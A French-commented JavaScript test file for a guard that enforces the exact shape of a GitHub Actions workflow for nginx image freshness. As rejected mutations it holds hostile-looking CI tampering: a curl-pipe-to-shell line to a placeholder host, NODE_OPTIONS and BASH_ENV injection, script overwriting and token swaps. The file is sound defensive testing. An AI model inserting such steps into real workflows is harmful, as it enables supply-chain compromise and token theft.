// NGINX-FRAICHEUR, garde de FORME du workflow quotidien de fraîcheur
// (décision « 1 » du propriétaire, puis relecteurs A et B, 2026-12-01) : le
// workflow réel est admis ; TOUT écart de forme (racine, déclencheurs,
// `concurrency`, job de contrôle, job de suivi) est refusé à son message
// exact. Aucune analyse de shell. La lecture du texte YAML, les versions des
// actions et le branchement dans la CLI sont dans
// nginx-followup-policy-source.test.mjs. Importé par
// check-workflow-privileges.test.mjs.
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import test from 'node:test';
import { fileURLToPath } from 'node:url';

import { parse as parseYaml, stringify as stringifyYaml } from 'yaml';

import {
    ALLOWED_JOB_WRITES,
    checkWorkflows,
    NGINX_FRESHNESS_WORKFLOW,
} from './check-workflow-privileges.mjs';
import {
    ciActionVersions,
    exactShapeErrors,
    NGINX_CHECK_RUN,
    NGINX_FOLLOWUP_CONDITION,
    nginxFollowupContentErrors,
    nginxFollowupErrors,
    nginxWorkflowShape,
} from './nginx-followup-policy.mjs';
import { NGINX_FRESHNESS_CRON } from './nginx-relay-constants.mjs';
import { runtimeAssertion } from './runtime-version-workflow.mjs';

const ROOT = fileURLToPath(new URL('..', import.meta.url));
const read = (file) =>
    readFileSync(join(ROOT, '.github/workflows', file), 'utf8');
const source = () => read(NGINX_FRESHNESS_WORKFLOW);
const ciSource = () => read('ci.yml');
const workflow = () => parseYaml(source());
const { versions: VERSIONS, errors: VERSION_ERRORS } = ciActionVersions(
    parseYaml(ciSource())
);
const CHECKOUT = VERSIONS['actions/checkout'];
const SETUP_NODE = VERSIONS['actions/setup-node'];
const F = `${NGINX_FRESHNESS_WORKFLOW} : `;
const P = `${F}jobs.followup`;
const C = `${F}jobs.freshness`;
const show = (value) => JSON.stringify(value);
const errorsOf = (mutate) => {
    const bad = workflow();
    mutate(bad);
    return nginxFollowupErrors(bad, VERSIONS);
};
const run = (w) => w.jobs.followup.steps[3];
const check = (w) => w.jobs.freshness.steps[3];
// La CLI lit ci.yml et le workflow nginx sous forme de texte.
const contentErrors = (nginx, ci = ciSource()) =>
    nginxFollowupContentErrors([
        { file: 'ci.yml', content: ci },
        { file: NGINX_FRESHNESS_WORKFLOW, content: nginx },
    ]);

test('nginx : le workflow réel est admis ; il est la forme exacte', () => {
    assert.deepEqual(VERSION_ERRORS, []);
    assert.match(CHECKOUT, /^actions\/checkout@/);
    assert.match(SETUP_NODE, /^actions\/setup-node@/);
    const real = workflow();
    assert.deepEqual(nginxFollowupErrors(real, VERSIONS), []);
    assert.deepEqual(contentErrors(source()), []);
    assert.deepEqual(real, nginxWorkflowShape(VERSIONS));
    // Valeurs tirées de leurs sources uniques.
    assert.deepEqual(real.on.schedule, [{ cron: NGINX_FRESHNESS_CRON }]);
    for (const job of ['freshness', 'followup']) {
        assert.deepEqual(real.jobs[job].steps[0].uses, CHECKOUT);
        assert.deepEqual(real.jobs[job].steps[1].uses, SETUP_NODE);
        assert.deepEqual(real.jobs[job].steps[2], runtimeAssertion('node'));
    }
    // `check` est la DERNIÈRE étape du contrôle, l'appel exact du contrôle.
    assert.equal(real.jobs.freshness.steps.at(-1).id, 'check');
    assert.equal(real.jobs.freshness.steps.at(-1).run, NGINX_CHECK_RUN);
    assert.deepEqual(real.jobs.followup.steps[3], {
        name: "Ouvrir, actualiser ou fermer l'issue unique",
        env: {
            GH_TOKEN: '${{ github.token }}',
            CODE: '${{ needs.freshness.outputs.code }}',
            SINCE: '${{ needs.freshness.outputs.since }}',
        },
        run: 'node tools/nginx-digest-followup.mjs',
    });
    assert.deepEqual(real.jobs.followup.permissions, {
        contents: 'read',
        issues: 'write',
    });
    // Garde générale des écritures : le job qui écrit est lié à `main`, et
    // `contents: read` n'est pas une écriture.
    const general = (w, writes = ALLOWED_JOB_WRITES) =>
        checkWorkflows(
            [{ file: NGINX_FRESHNESS_WORKFLOW, content: stringifyYaml(w) }],
            {
                writes: {
                    [NGINX_FRESHNESS_WORKFLOW]:
                        writes[NGINX_FRESHNESS_WORKFLOW],
                },
                handovers: {},
            }
        );
    assert.deepEqual(general(real), []);
    assert.ok(general(real, {}).length > 0, 'écriture non listée refusée');
    // `if: !cancelled()` SEUL est refusé par la garde générale (règle 3) :
    // d'où la tête `github.ref == 'refs/heads/main' &&` gardée.
    const unbound = workflow();
    unbound.jobs.followup.if = '!cancelled()';
    assert.deepEqual(general(unbound), [
        `${NGINX_FRESHNESS_WORKFLOW} › followup : un job qui écrit doit porter \`if: github.ref == 'refs/heads/main' && …\`, sans \`||\` ; sinon un lancement depuis une autre ref écrit avec le code de cette ref.`,
    ]);
    assert.deepEqual(nginxFollowupErrors(unbound, VERSIONS), [
        `${P}.if : ${show(NGINX_FOLLOWUP_CONDITION)} attendu, trouvé "!cancelled()"`,
    ]);
});

test('nginx : chaque écart de forme du job de suivi est refusé à son message exact', () => {
    const cases = [
        // Étape ajoutée, avant ou après.
        [
            (w) => w.jobs.followup.steps.push({ run: 'echo ok' }),
            [`${P}.steps : 5 éléments, 4 attendus`],
        ],
        [
            (w) =>
                w.jobs.followup.steps.unshift({ uses: 'actions/checkout@v7' }),
            [`${P}.steps : 5 éléments, 4 attendus`],
        ],
        [
            (w) => w.jobs.followup.steps.pop(),
            [`${P}.steps : 3 éléments, 4 attendus`],
        ],
        [(w) => (w.jobs.followup.steps = {}), [`${P}.steps : liste attendue`]],
        // `shell:`, sur l'étape Node ou en changeant la vérification.
        [
            (w) => (run(w).shell = 'bash'),
            [`${P}.steps[3] : clé non admise « shell »`],
        ],
        [
            (w) => (run(w).shell = 'node {0}'),
            [`${P}.steps[3] : clé non admise « shell »`],
        ],
        [
            (w) => (w.jobs.followup.steps[2].shell = 'node {0}'),
            [`${P}.steps[2].shell : "bash" attendu, trouvé "node {0}"`],
        ],
        // `container:`, `services:`, `continue-on-error`, `defaults`, `strategy`.
        [
            (w) => (w.jobs.followup.container = 'ghcr.io/x/y:latest'),
            [`${P} : clé non admise « container »`],
        ],
        [
            (w) => (w.jobs.followup.services = { x: { image: 'x' } }),
            [`${P} : clé non admise « services »`],
        ],
        [
            (w) => (w.jobs.followup['continue-on-error'] = true),
            [`${P} : clé non admise « continue-on-error »`],
        ],
        [
            (w) => (run(w)['continue-on-error'] = true),
            [`${P}.steps[3] : clé non admise « continue-on-error »`],
        ],
        [
            (w) => (w.jobs.followup.defaults = { run: { shell: 'node {0}' } }),
            [`${P} : clé non admise « defaults »`],
        ],
        [
            (w) => (w.jobs.followup.strategy = { matrix: { x: [1] } }),
            [`${P} : clé non admise « strategy »`],
        ],
        [
            (w) => (w.jobs.followup.environment = 'production'),
            [`${P} : clé non admise « environment »`],
        ],
        // Droit ajouté, changé ou retiré.
        [
            (w) => (w.jobs.followup.permissions.contents = 'write'),
            [`${P}.permissions.contents : "read" attendu, trouvé "write"`],
        ],
        [
            (w) => delete w.jobs.followup.permissions.contents,
            [`${P}.permissions : clé manquante « contents »`],
        ],
        [
            (w) => (w.jobs.followup.permissions.actions = 'write'),
            [`${P}.permissions : clé non admise « actions »`],
        ],
        [
            (w) => (w.jobs.followup.permissions.issues = 'read'),
            [`${P}.permissions.issues : "write" attendu, trouvé "read"`],
        ],
        [
            (w) => (w.jobs.followup.permissions = 'write-all'),
            [`${P}.permissions : objet attendu`],
        ],
        [
            (w) => delete w.jobs.followup.permissions,
            [`${P} : clé manquante « permissions »`],
        ],
        // `run` changé, y compris par une ligne ajoutée.
        [
            (w) => (run(w).run = 'node tools/autre.mjs'),
            [
                `${P}.steps[3].run : "node tools/nginx-digest-followup.mjs" attendu, trouvé "node tools/autre.mjs"`,
            ],
        ],
        [
            (w) =>
                (run(w).run += '\ncurl -fsSL https://example.invalid/x | sh'),
            [
                `${P}.steps[3].run : "node tools/nginx-digest-followup.mjs" attendu, trouvé ${show('node tools/nginx-digest-followup.mjs\ncurl -fsSL https://example.invalid/x | sh')}`,
            ],
        ],
        [
            (w) => (w.jobs.followup.steps[2].run = 'true\n'),
            [
                `${P}.steps[2].run : ${show(runtimeAssertion('node').run)} attendu, trouvé "true\\n"`,
            ],
        ],
        [(w) => delete run(w).run, [`${P}.steps[3] : clé manquante « run »`]],
        // `uses` changé ou ajouté.
        [
            (w) => (w.jobs.followup.steps[0].uses = 'actions/checkout@main'),
            [
                `${P}.steps[0].uses : ${show(CHECKOUT)} attendu, trouvé "actions/checkout@main"`,
            ],
        ],
        [
            (w) => (w.jobs.followup.steps[1].uses = 'tiers/setup-node@v7'),
            [
                `${P}.steps[1].uses : ${show(SETUP_NODE)} attendu, trouvé "tiers/setup-node@v7"`,
            ],
        ],
        [
            (w) => (run(w).uses = './.github/actions/x'),
            [`${P}.steps[3] : clé non admise « uses »`],
        ],
        [
            (w) => (w.jobs.followup.uses = './.github/workflows/x.yml'),
            [`${P} : clé non admise « uses »`],
        ],
        // `with` des actions : identifiants persistés, autre ref, autre Node.
        [
            (w) =>
                (w.jobs.followup.steps[0].with['persist-credentials'] = true),
            [
                `${P}.steps[0].with.persist-credentials : false attendu, trouvé true`,
            ],
        ],
        [
            (w) =>
                (w.jobs.followup.steps[0].with['persist-credentials'] =
                    'false'),
            [
                `${P}.steps[0].with.persist-credentials : false attendu, trouvé "false"`,
            ],
        ],
        [
            (w) => (w.jobs.followup.steps[0].with.ref = 'refs/pull/1/merge'),
            [`${P}.steps[0].with : clé non admise « ref »`],
        ],
        [
            (w) =>
                (w.jobs.followup.steps[1].with['node-version-file'] =
                    'x/.nvmrc'),
            [
                `${P}.steps[1].with.node-version-file : ".nvmrc" attendu, trouvé "x/.nvmrc"`,
            ],
        ],
        // `env` ajouté (étape, autre étape, job), valeur changée, clé renommée.
        [
            (w) => (run(w).env.NODE_OPTIONS = '--require ./x.js'),
            [`${P}.steps[3].env : clé non admise « NODE_OPTIONS »`],
        ],
        [
            (w) =>
                (w.jobs.followup.steps[0].env = {
                    GH_TOKEN: '${{ github.token }}',
                }),
            [`${P}.steps[0] : clé non admise « env »`],
        ],
        [
            (w) => (w.jobs.followup.env = { BASH_ENV: '/tmp/x' }),
            [`${P} : clé non admise « env »`],
        ],
        [
            (w) => (run(w).env.GH_TOKEN = '${{ secrets.PAT }}'),
            [
                `${P}.steps[3].env.GH_TOKEN : "\${{ github.token }}" attendu, trouvé "\${{ secrets.PAT }}"`,
            ],
        ],
        [
            (w) => (run(w).env.CODE = '${{ needs.freshness.result }}'),
            [
                `${P}.steps[3].env.CODE : "\${{ needs.freshness.outputs.code }}" attendu, trouvé "\${{ needs.freshness.result }}"`,
            ],
        ],
        [
            (w) => {
                run(w).env.GITHUB_TOKEN = run(w).env.GH_TOKEN;
                delete run(w).env.GH_TOKEN;
            },
            [
                `${P}.steps[3].env : clé non admise « GITHUB_TOKEN »`,
                `${P}.steps[3].env : clé manquante « GH_TOKEN »`,
            ],
        ],
        [(w) => delete run(w).env, [`${P}.steps[3] : clé manquante « env »`]],
        // Expression `${{ }}` dans un `run`.
        [
            (w) =>
                (run(w).run =
                    'node tools/nginx-digest-followup.mjs "${{ needs.freshness.outputs.code }}"'),
            [`${P}.steps[3].run : expression \${{ }} interdite dans un run`],
        ],
        [
            (w) =>
                (w.jobs.followup.steps[2].run = 'echo ${{ github.token }}\n'),
            [`${P}.steps[2].run : expression \${{ }} interdite dans un run`],
        ],
        // Runner, condition, dépendances, délai, nom, conditions d'étape.
        [
            (w) => (w.jobs.followup['runs-on'] = 'self-hosted'),
            [`${P}.runs-on : "ubuntu-24.04" attendu, trouvé "self-hosted"`],
        ],
        [
            (w) =>
                (w.jobs.followup['runs-on'] = ['ubuntu-24.04', 'self-hosted']),
            [
                `${P}.runs-on : "ubuntu-24.04" attendu, trouvé ["ubuntu-24.04","self-hosted"]`,
            ],
        ],
        [
            (w) =>
                (w.jobs.followup.if =
                    "github.ref == 'refs/heads/main' && always()"),
            [
                `${P}.if : ${show(NGINX_FOLLOWUP_CONDITION)} attendu, trouvé "github.ref == 'refs/heads/main' && always()"`,
            ],
        ],
        [
            (w) => (w.jobs.followup.needs = ['autre']),
            [`${P}.needs[0] : "freshness" attendu, trouvé "autre"`],
        ],
        [
            (w) => (w.jobs.followup.needs = 'freshness'),
            [`${P}.needs : liste attendue`],
        ],
        [
            (w) => (w.jobs.followup['timeout-minutes'] = 360),
            [`${P}.timeout-minutes : 10 attendu, trouvé 360`],
        ],
        [
            (w) => (w.jobs.followup.name = 'Autre'),
            [
                `${P}.name : "Issue unique de suivi (main seulement)" attendu, trouvé "Autre"`,
            ],
        ],
        [
            (w) => (run(w).if = 'always()'),
            [`${P}.steps[3] : clé non admise « if »`],
        ],
        [
            (w) => (run(w)['working-directory'] = 'x'),
            [`${P}.steps[3] : clé non admise « working-directory »`],
        ],
        [
            (w) => (run(w).id = 'check'),
            [`${P}.steps[3] : clé non admise « id »`],
        ],
        // Plusieurs écarts : tous nommés.
        [
            (w) => {
                w.jobs.followup.container = 'x';
                run(w).shell = 'bash';
                w.jobs.followup.permissions.contents = 'write';
            },
            [
                `${P} : clé non admise « container »`,
                `${P}.permissions.contents : "read" attendu, trouvé "write"`,
                `${P}.steps[3] : clé non admise « shell »`,
            ],
        ],
    ];
    for (const [mutate, expected] of cases)
        assert.deepEqual(errorsOf(mutate), expected, mutate.toString());
});

// Formes des relecteurs (A : R1 ; B : M01-M53), refusées chacune à son
// message exact, sur la racine, les déclencheurs et le job de contrôle.
test('nginx : racine, déclencheurs, concurrency et job de contrôle exacts', () => {
    const cases = [
        // Racine.
        [
            (w) => (w.env = { NODE_OPTIONS: '--require ./x.js' }),
            [`${F}racine : clé non admise « env »`],
        ],
        [
            (w) => (w.defaults = { run: { shell: 'node {0}' } }),
            [`${F}racine : clé non admise « defaults »`],
        ],
        [
            (w) => (w.permissions = { contents: 'read', issues: 'write' }),
            [`${F}permissions : clé non admise « issues »`],
        ],
        [
            (w) => (w.name = 'Autre'),
            [
                `${F}name : "Fraîcheur de l'image nginx du relais" attendu, trouvé "Autre"`,
            ],
        ],
        [
            (w) => (w.jobs.autre = { 'runs-on': 'ubuntu-24.04', steps: [] }),
            [`${F}jobs : clé non admise « autre »`],
        ],
        [
            (w) => delete w.jobs.followup,
            [`${F}jobs : clé manquante « followup »`],
        ],
        // `concurrency` (B M24, M25) : deux runs simultanés ouvriraient deux
        // issues.
        [
            (w) => (w.concurrency['cancel-in-progress'] = true),
            [`${F}concurrency.cancel-in-progress : false attendu, trouvé true`],
        ],
        [
            (w) =>
                (w.concurrency.group =
                    'nginx-digest-freshness-${{ github.run_id }}'),
            [
                `${F}concurrency.group : "nginx-digest-freshness" attendu, trouvé "nginx-digest-freshness-\${{ github.run_id }}"`,
            ],
        ],
        [
            (w) => delete w.concurrency,
            [`${F}racine : clé manquante « concurrency »`],
        ],
        // Déclencheurs (B M49, M50, M31) : le chien de garde ne se tait pas.
        [
            (w) => (w.on.schedule[0].cron = '0 0 31 2 *'),
            [
                `${F}on.schedule[0].cron : ${show(NGINX_FRESHNESS_CRON)} attendu, trouvé "0 0 31 2 *"`,
            ],
        ],
        [
            (w) => (w.on.schedule = []),
            [`${F}on.schedule : 0 éléments, 1 attendus`],
        ],
        [
            (w) =>
                (w.on.workflow_dispatch = {
                    inputs: { x: { type: 'string' } },
                }),
            [
                `${F}on.workflow_dispatch : null attendu, trouvé {"inputs":{"x":{"type":"string"}}}`,
            ],
        ],
        [
            (w) => (w.on.pull_request = null),
            [`${F}on : clé non admise « pull_request »`],
        ],
        // Job de contrôle : étape avant `check` (B M26 : NODE_OPTIONS dans
        // GITHUB_ENV forge `code=0` ; M27 : réécrit le script), étape après
        // (A R1, B M40 : fermeture sur un run rouge).
        [
            (w) =>
                w.jobs.freshness.steps.splice(3, 0, {
                    run: 'echo "NODE_OPTIONS=--import=data:text/javascript,x" >> "$GITHUB_ENV"',
                }),
            [`${C}.steps : 5 éléments, 4 attendus`],
        ],
        [
            (w) =>
                w.jobs.freshness.steps.splice(3, 0, {
                    run: "printf 'x' > tools/generator-platform/check-nginx-digest.mjs",
                }),
            [`${C}.steps : 5 éléments, 4 attendus`],
        ],
        [
            (w) => w.jobs.freshness.steps.push({ run: 'exit 1' }),
            [`${C}.steps : 5 éléments, 4 attendus`],
        ],
        // B M28 (checkout d'une autre ref), M29 (self-hosted), M30 (action
        // locale), M51 (`bun run`, sans bun), M53 (délai d'une minute), M39.
        [
            (w) => (w.jobs.freshness.steps[0].with.ref = 'refs/pull/1/merge'),
            [`${C}.steps[0].with : clé non admise « ref »`],
        ],
        [
            (w) => (w.jobs.freshness['runs-on'] = 'self-hosted'),
            [`${C}.runs-on : "ubuntu-24.04" attendu, trouvé "self-hosted"`],
        ],
        [
            (w) => (w.jobs.freshness.steps[1].uses = './.github/actions/x'),
            [
                `${C}.steps[1].uses : ${show(SETUP_NODE)} attendu, trouvé "./.github/actions/x"`,
            ],
        ],
        [
            (w) => (check(w).run = 'bun run check:nginx-digest'),
            [
                `${C}.steps[3].run : ${show(NGINX_CHECK_RUN)} attendu, trouvé "bun run check:nginx-digest"`,
            ],
        ],
        [
            (w) => (w.jobs.freshness['timeout-minutes'] = 1),
            [`${C}.timeout-minutes : 10 attendu, trouvé 1`],
        ],
        [
            (w) => (check(w)['continue-on-error'] = true),
            [`${C}.steps[3] : clé non admise « continue-on-error »`],
        ],
        // Sorties, `id`, `env` et clés de l'étape `check` ; droits du contrôle.
        [
            (w) => (w.jobs.freshness.outputs.code = '0'),
            [
                `${C}.outputs.code : "\${{ steps.check.outputs.code }}" attendu, trouvé "0"`,
            ],
        ],
        [
            (w) => (w.jobs.freshness.outputs.since = '1'),
            [
                `${C}.outputs.since : "\${{ steps.check.outputs.since }}" attendu, trouvé "1"`,
            ],
        ],
        [(w) => delete check(w).id, [`${C}.steps[3] : clé manquante « id »`]],
        [
            (w) => (check(w).env.NODE_OPTIONS = '--require ./x.js'),
            [`${C}.steps[3].env : clé non admise « NODE_OPTIONS »`],
        ],
        [
            (w) => (check(w).shell = 'bash'),
            [`${C}.steps[3] : clé non admise « shell »`],
        ],
        [
            (w) => (w.jobs.freshness.permissions.issues = 'write'),
            [`${C}.permissions : clé non admise « issues »`],
        ],
        [
            (w) => (w.jobs.freshness.container = 'x'),
            [`${C} : clé non admise « container »`],
        ],
        [
            (w) => (w.jobs.freshness.env = { BASH_ENV: '/tmp/x' }),
            [`${C} : clé non admise « env »`],
        ],
    ];
    for (const [mutate, expected] of cases)
        assert.deepEqual(errorsOf(mutate), expected, mutate.toString());
    // B M52 : `check` déplacée AVANT le checkout (elle lancerait l'ancien
    // contrôle ou rien) : refusée ; chaque message porte sur une étape.
    const moved = errorsOf((w) =>
        w.jobs.freshness.steps.unshift(w.jobs.freshness.steps.pop())
    );
    assert.ok(
        moved.includes(`${C}.steps[0] : clé non admise « id »`),
        moved.join('\n')
    );
    assert.ok(
        moved.includes(`${C}.steps[3] : clé manquante « id »`),
        moved.join('\n')
    );
    assert.ok(
        moved.every((error) => error.startsWith(`${C}.steps[`)),
        moved.join('\n')
    );
});

// R3 de la validation de #52 : trois comparaisons dont la rigueur n'était
// figée par aucun test (mutants V3, V6, V7).
test("nginx : une action au préfixe voisin n'est pas une version de checkout (V3)", () => {
    const ci = {
        jobs: {
            build: {
                steps: [
                    { uses: 'actions/checkout@v7' },
                    { uses: 'actions/checkout-x@v1' },
                    { uses: 'actions/setup-node@v6' },
                ],
            },
        },
    };
    assert.deepEqual(ciActionVersions(ci), {
        versions: {
            'actions/checkout': 'actions/checkout@v7',
            'actions/setup-node': 'actions/setup-node@v6',
        },
        errors: [],
    });
});

test('nginx : les comparaisons de valeur sont strictes, sans coercition (V6)', () => {
    const cases = [
        ['', false],
        [0, false],
        [false, 0],
        ['10', 10],
        [10, '10'],
        [null, undefined],
        [undefined, null],
    ];
    for (const [actual, expected] of cases)
        assert.deepEqual(
            exactShapeErrors({ k: actual }, { k: expected }),
            [
                `k : ${show(expected) ?? 'rien'} attendu, trouvé ${show(actual) ?? 'rien'}`,
            ],
            `${show(actual)} contre ${show(expected)}`
        );
    assert.deepEqual(exactShapeErrors({ k: false }, { k: false }), []);
});

test("nginx : seules les clés propres comptent, pas celles d'Object.prototype (V7)", () => {
    for (const key of ['constructor', 'toString', 'hasOwnProperty']) {
        assert.deepEqual(
            exactShapeErrors({ a: 1, [key]: 1 }, { a: 1 }),
            [`racine : clé non admise « ${key} »`],
            `clé en trop ${key}`
        );
        assert.deepEqual(
            exactShapeErrors({}, { [key]: 1 }),
            [`racine : clé manquante « ${key} »`],
            `clé manquante ${key}`
        );
    }
});
